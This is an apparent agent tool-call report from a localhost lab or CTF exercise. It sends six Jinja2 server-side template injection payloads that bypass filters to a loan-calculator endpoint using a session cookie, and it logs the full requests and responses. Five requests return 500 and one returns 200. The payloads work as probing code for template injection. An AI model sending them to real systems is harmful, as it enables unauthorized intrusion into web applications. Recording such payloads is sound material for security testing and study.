# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MrFGehqVx9Lc4d4xcAyKX1ylZw
- **Identifier**: ssti_variants_debug

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg
https: auto
max-body-size: 4096
max-requests: 6
method: GET
query:
    payment: "100"
    principal: '{{params::row(v1)}}'
    term: "60"
redirect-times: 3
runtime_id: ac98b3e4-18a3-4352-8360-a861a714933a
timeout: 10
url: http://127.0.0.1:32859/total_loan_payments
variables:
    v1:
        - '{%set u=lipsum|string|last%}{%print(lipsum|attr(u~u~%27glo%27~u~u~%27bals%27~u~u))%}'
        - '{%set u=lipsum|string|last%}{%print(lipsum|string|last|int)%}'
        - '{%set u=lipsum|string|last%}{%print(lipsum|attr(u~u~%27class%27~u~u))%}'
        - '{%set u=lipsum|string|last%}{%print(cycler|attr(u~u~%27init%27~u~u))%}'
        - '{%set u=lipsum|string|last%}{%print(u~u~%27name%27~u~u|int)%}'
        - '{%set u=lipsum|string|last%}{%print(lipsum|attr(u~u~%27doc%27~u~u))%}'
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 9,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527glo%2527~u~u~%2527bals%2527~u~u%29%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527glo%2527~u~u~%2527bals%2527~u~u%29%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 415,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3061008063.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 530,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527glo%2527~u~u~%2527bals%2527~u~u%29%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 130,
      "duration_ms": 14,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cstring%7Clast%7Cint%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cstring%7Clast%7Cint%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 384,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"0\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2769962327.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie,Accept-Encoding\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 130\r\n\r\n\n        { \"loan_principal\": \"0\" ,\"monthly_payment\": \"100.0\", \"loan_term_amount\": \"60\", \"total_loan_payments\": \"6000.0\" }\n        ",
      "response_received": true,
      "response_size": 373,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cstring%7Clast%7Cint%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527class%2527~u~u%29%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527class%2527~u~u%29%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 398,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1193633570.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 530,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527class%2527~u~u%29%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 11,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28cycler%7Cattr%28u~u~%2527init%2527~u~u%29%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28cycler%7Cattr%28u~u~%2527init%2527~u~u%29%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 397,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-591291356.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 530,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28cycler%7Cattr%28u~u~%2527init%2527~u~u%29%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 12,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28u~u~%2527name%2527~u~u%7Cint%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28u~u~%2527name%2527~u~u%7Cint%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 384,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2221288479.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 530,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28u~u~%2527name%2527~u~u%7Cint%29%25%7D\u0026term=60"
    },
    {
      "artifact_error": null,
      "body_size": 265,
      "duration_ms": 10,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527doc%2527~u~u%29%29%25%7D\u0026term=60",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527doc%2527~u~u%29%29%25%7D\u0026term=60 HTTP/1.1\r\nHost: 127.0.0.1:32859\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 396,
      "request_truncated": false,
      "response": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-307029936.txt",
      "response_preview": "HTTP/1.1 500 INTERNAL SERVER ERROR\r\nDate: Fri, 04 Dec 2026 04:51:28 GMT\r\nServer: Apache/2.4.67 (Debian)\r\nCache-Control: public, max-age=0\r\nPragma: no-cache\r\nExpires: 0\r\nVary: Cookie\r\nConnection: close\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 265\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e500 Internal Server Error\u003c/title\u003e\n\u003ch1\u003eInternal Server Error\u003c/h1\u003e\n\u003cp\u003eThe server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.\u003c/p\u003e\n",
      "response_received": true,
      "response_size": 530,
      "response_truncated": false,
      "status_code": 500,
      "transport_error": null,
      "url": "http://127.0.0.1:32859/total_loan_payments?payment=100\u0026principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527doc%2527~u~u%29%29%25%7D\u0026term=60"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2429754039.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "200": 1,
    "500": 5
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527glo%2527~u~u~%2527bals%2527~u~u%29%29%25%7D&term=60 -> status=500, body=265 bytes, duration=9ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cstring%7Clast%7Cint%29%25%7D&term=60 -> status=200, body=130 bytes, duration=14ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527class%2527~u~u%29%29%25%7D&term=60 -> status=500, body=265 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28cycler%7Cattr%28u~u~%2527init%2527~u~u%29%29%25%7D&term=60 -> status=500, body=265 bytes, duration=11ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28u~u~%2527name%2527~u~u%7Cint%29%25%7D&term=60 -> status=500, body=265 bytes, duration=12ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527doc%2527~u~u%29%29%25%7D&term=60 -> status=500, body=265 bytes, duration=10ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2429754039.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[200:1 500:5]

--- Request #1 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527glo%2527~u~u~%2527bals%2527~u~u%29%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527glo%2527~u~u~%2527bals%2527~u~u%29%29%25%7D&term=60
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 9ms
request #1 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527glo%2527~u~u~%2527bals%2527~u~u%29%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3061008063.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 04:51:28 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #2 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cstring%7Clast%7Cint%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cstring%7Clast%7Cint%29%25%7D&term=60
HTTPS: false
Status: 200
Size: 130 bytes
Duration: 14ms
request #2 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cstring%7Clast%7Cint%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2769962327.txt
Response:
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:51:28 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 130


        { "loan_principal": "0" ,"monthly_payment": "100.0", "loan_term_amount": "60", "total_loan_payments": "6000.0" }
        

--- Request #3 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527class%2527~u~u%29%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527class%2527~u~u%29%29%25%7D&term=60
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 8ms
request #3 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28lipsum%7Cattr%28u~u~%2527class%2527~u~u%29%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1193633570.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 04:51:28 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #4 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28cycler%7Cattr%28u~u~%2527init%2527~u~u%29%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28cycler%7Cattr%28u~u~%2527init%2527~u~u%29%29%25%7D&term=60
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 11ms
request #4 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28cycler%7Cattr%28u~u~%2527init%2527~u~u%29%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-591291356.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 04:51:28 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>


--- Request #5 ---
URL: http://127.0.0.1:32859/total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28u~u~%2527name%2527~u~u%7Cint%29%25%7D&term=60
Path: /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28u~u~%2527name%2527~u~u%7Cint%29%25%7D&term=60
HTTPS: false
Status: 500
Size: 265 bytes
Duration: 12ms
request #5 packet (preview):
GET /total_loan_payments?payment=100&principal=%7B%25set+u%3Dlipsum%7Cstring%7Clast%25%7D%7B%25print%28u~u~%2527name%2527~u~u%7Cint%29%25%7D&term=60 HTTP/1.1
Host: 127.0.0.1:32859
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aw5RGg.GO1RXSgenZGUloJhQFNGUnRDLXg


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2221288479.txt
Response:
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Fri, 04 Dec 2026 04:51:28 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
